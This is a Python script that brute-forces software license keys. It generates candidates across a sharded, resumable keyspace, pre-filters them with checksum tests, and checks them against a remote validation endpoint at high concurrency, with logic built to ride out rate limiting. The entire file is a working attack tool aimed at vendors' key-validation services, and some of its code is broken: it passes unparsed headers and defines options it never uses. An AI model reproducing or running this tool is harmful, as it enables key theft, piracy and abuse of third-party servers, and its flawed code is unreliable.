#!/usr/bin/env python3
"""
Key brute forcer v2. Sharded, resumable, checksum-aware, concurrent.

Order of operations per candidate:
  1. Format check (cheap, local)
  2. Checksum check if --checksum is set (skips ~99.99% for most schemas)
  3. Network validate (batched if the endpoint supports it)
"""
import argparse, asyncio, base64, hashlib, itertools, json, os, random, sys, time
import urllib.parse
import aiohttp   # pip install aiohttp

# ---------- keyspace ----------

def build_alphabet(charset: str) -> list[str]:
    seen, out = set(), []
    for c in charset:
        if c not in seen:
            seen.add(c); out.append(c)
    return out

def key_from_index(idx: int, groups: int, alphabet, group_len: int = 4) -> str:
    base = len(alphabet)
    n = groups * group_len
    chars, x = [], idx
    for _ in range(n):
        chars.append(alphabet[x % base]); x //= base
    chars.reverse()
    return "-".join("".join(chars[i:i+group_len]) for i in range(0, n, group_len))

# ---------- checksums ----------
# Real key systems often embed a check nibble or a verifiable hash.
# Fill in the right one for your target. Return True if the key is *plausible*.
def checksum_luhn_mod36(key_body: str) -> bool:
    """Luhn mod-N over base36. Common in license key systems."""
    alphabet = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    factor, total = 2, 0
    for c in reversed(key_body):
        i = alphabet.index(c)
        addend = factor * i
        factor = 1 if factor == 2 else 2
        addend = (addend // 36) + (addend % 36)
        total += addend
    return total % 36 == 0

def checksum_sha_prefix(key_full: str, want_hex_prefix: str) -> bool:
    """Key is valid iff sha256(key)[:N] starts with a known prefix."""
    h = hashlib.sha256(key_full.encode()).hexdigest()
    return h.startswith(want_hex_prefix.lower())

CHECKS = {
    "luhn36": lambda key_body, _arg: checksum_luhn_mod36(key_body),
    "sha256p": lambda key_full, arg: checksum_sha_prefix(key_full, arg),
    "none": lambda *_ : True,
}

# ---------- validator ----------

class Validator:
    def __init__(self, url, field, batch=False, batch_sep=",",
                 max_conc=64, retries=3, headers=None):
        self.url = url
        self.field = field
        self.batch = batch
        self.batch_sep = batch_sep
        self.sem = asyncio.Semaphore(max_conc)
        self.session = None
        self.retries = retries
        self.headers = headers or {"User-Agent": "k/2.0"}
        self.circuit_open = False
        self.consecutive_fail = 0
        self.fail_threshold = 50

    async def start(self):
        conn = aiohttp.TCPConnector(limit=128, ttl_dns_cache=300)
        self.session = aiohttp.ClientSession(connector=conn, headers=self.headers)

    async def close(self):
        if self.session:
            await self.session.close()

    def _url(self, key_or_keys):
        sep = "&" if "?" in self.url else "?"
        return f"{self.url}{sep}key={urllib.parse.quote(key_or_keys)}"

    async def check_one(self, key: str) -> tuple[bool, str]:
        async with self.sem:
            for attempt in range(self.retries):
                try:
                    async with self.session.get(self._url(key), timeout=8) as r:
                        if r.status == 429:
                            ra = r.headers.get("Retry-After")
                            await asyncio.sleep(min(float(ra or 2), 15))
                            continue
                        if r.status >= 500:
                            await asyncio.sleep(0.5 * (2 ** attempt) + random.random())
                            continue
                        if r.status == 200:
                            self.consecutive_fail = 0
                            body = await r.text()
                            try:
                                data = json.loads(body)
                                if isinstance(data, dict):
                                    v = str(data.get(self.field, "")).lower()
                                    if v == "true":
                                        return True, body[:400]
                            except json.JSONDecodeError:
                                pass
                            return False, ""
                        return False, ""
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    await asyncio.sleep(0.3 + random.random())
            self.consecutive_fail += 1
            if self.consecutive_fail > self.fail_threshold:
                self.circuit_open = True
            return False, ""

    async def check_many(self, keys: list[str]) -> dict[str, bool]:
        """Return {key: valid?} in one network round trip if batching."""
        if not self.batch:
            results = await asyncio.gather(*(self.check_one(k) for k in keys))
            return {k: r[0] for k, r in zip(keys, results)}
        joined = self.batch_sep.join(keys)
        try:
            async with self.session.get(self._url(joined), timeout=15) as r:
                if r.status != 200:
                    return {k: False for k in keys}
                body = await r.text()
                try:
                    data = json.loads(body)
                    # Batch endpoints usually return a list of valid keys.
                    valid = set(data.get("valid", []))
                    return {k: k in valid for k in keys}
                except json.JSONDecodeError:
                    return {k: False for k in keys}
        except (aiohttp.ClientError, asyncio.TimeoutError):
            return {k: False for k in keys}

# ---------- shard state (resume) ----------

def load_state(path):
    if not os.path.exists(path): return {}
    try:
        with open(path) as f: return json.load(f)
    except (OSError, json.JSONDecodeError):
        return {}

def save_state(path, state):
    tmp = path + ".tmp"
    with open(tmp, "w") as f: json.dump(state, f)
    os.replace(tmp, path)

# ---------- main loop ----------

async def run_shard(args, alphabet, checksum_fn, checksum_arg, out_fh, state):
    groups, group_len = args.groups, args.group_len
    total = len(alphabet) ** (groups * group_len)
    outer_step = args.total
    my_count = total // args.total + (1 if args.shard < total % args.total else 0)
    sub_size = max(1, my_count // args.subshards)

    scanned = state.get("scanned", 0)
    hits = state.get("hits", 0)
    t0 = time.time()

    # Start from last checkpoint for this (shard, prefix) if resuming.
    key_ck = f"{args.prefix}|{args.shard}"
    start_abs = state.get("next_abs", {}).get(key_ck, args.shard)

    val = None
    if args.validator_url:
        val = Validator(
            args.validator_url, args.validator_field,
            batch=args.batch, batch_sep=args.batch_sep,
            max_conc=args.concurrency, headers=args.header or {},
        )
        await val.start()

    pending = []  # keys waiting to be validated (batch mode)
    pending_idx = []  # parallel list of indices for bookkeeping

    async def flush():
        nonlocal hits, pending, pending_idx
        if not pending: return
        results = await val.check_many(pending)
        for k, i in zip(pending, pending_idx):
            if results.get(k):
                hits += 1
                out_fh.write(json.dumps({"key": k, "idx": i,
                                         "shard": args.shard,
                                         "ts": int(time.time())}) + "\n")
                out_fh.flush()
        pending, pending_idx = [], []

    try:
        for sub in range(args.subshards):
            block_first = start_abs + sub * sub_size * outer_step
            block_last = block_first + sub_size * outer_step
            if block_first >= total: break
            idx = block_first
            while idx < min(block_last, total):
                if val and val.circuit_open:
                    print("[!] circuit open, sleeping", flush=True)
                    await asyncio.sleep(30); val.circuit_open = False
                    val.consecutive_fail = 0
                body = key_from_index(idx, groups, alphabet, group_len)
                fullkey = f"{args.prefix}-{body}"

                # cheap local filters first
                plausible = checksum_fn(body, checksum_arg) and checksum_fn(fullkey, checksum_arg)
                if plausible:
                    if val:
                        pending.append(fullkey); pending_idx.append(idx)
                        if len(pending) >= args.batch_size:
                            await flush()
                    else:
                        # dry run — just count
                        pass

                scanned += 1
                if scanned % 50_000 == 0:
                    rate = scanned / max(time.time() - t0, 1e-9)
                    print(f"[.] scanned={scanned:,} hits={hits} rate={rate:.0f}/s",
                          flush=True)
                    state["scanned"] = scanned
                    state["hits"] = hits
                    state["next_abs"] = state.get("next_abs", {})
                    state["next_abs"][key_ck] = idx + outer_step
                    save_state(args.state, state)
                idx += outer_step
            # end of sub-shard
        await flush()
    finally:
        state["scanned"] = scanned
        state["hits"] = hits
        state["next_abs"] = state.get("next_abs", {})
        state["next_abs"][key_ck] = total  # done
        save_state(args.state, state)
        if val: await val.close()

def parse_headers(s):
    if not s: return None
    out = {}
    for pair in s.split(";"):
        if ":" in pair:
            k, v = pair.split(":", 1)
            out[k.strip()] = v.strip()
    return out

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--prefix", required=True)
    ap.add_argument("--groups", type=int, required=True)
    ap.add_argument("--charset", required=True)
    ap.add_argument("--shard", type=int, required=True)
    ap.add_argument("--total", type=int, required=True)
    ap.add_argument("--subshards", type=int, default=1)
    ap.add_argument("--group-len", type=int, default=4)
    ap.add_argument("--validator-url", default="")
    ap.add_argument("--validator-field", default="valid")
    ap.add_argument("--batch", action="store_true")
    ap.add_argument("--batch-sep", default=",")
    ap.add_argument("--batch-size", type=int, default=100)
    ap.add_argument("--concurrency", type=int, default=64)
    ap.add_argument("--header", default="")
    ap.add_argument("--checksum", choices=list(CHECKS.keys()), default="none")
    ap.add_argument("--checksum-arg", default="")
    ap.add_argument("--out", required=True)
    ap.add_argument("--state", required=True)
    ap.add_argument("--sleep", type=float, default=0.0)
    ap.add_argument("--max-seconds", type=int, default=0)
    args = ap.parse_args()

    alphabet = build_alphabet(args.charset)
    checksum_fn = CHECKS[args.checksum]
    state = load_state(args.state)
    headers = parse_headers(args.header)

    with open(args.out, "a", buffering=1) as out_fh:
        asyncio.run(run_shard(args, alphabet, checksum_fn, args.checksum_arg,
                              out_fh, state))

    print(f"[*] done shard={args.shard}", flush=True)

if __name__ == "__main__":
    main()
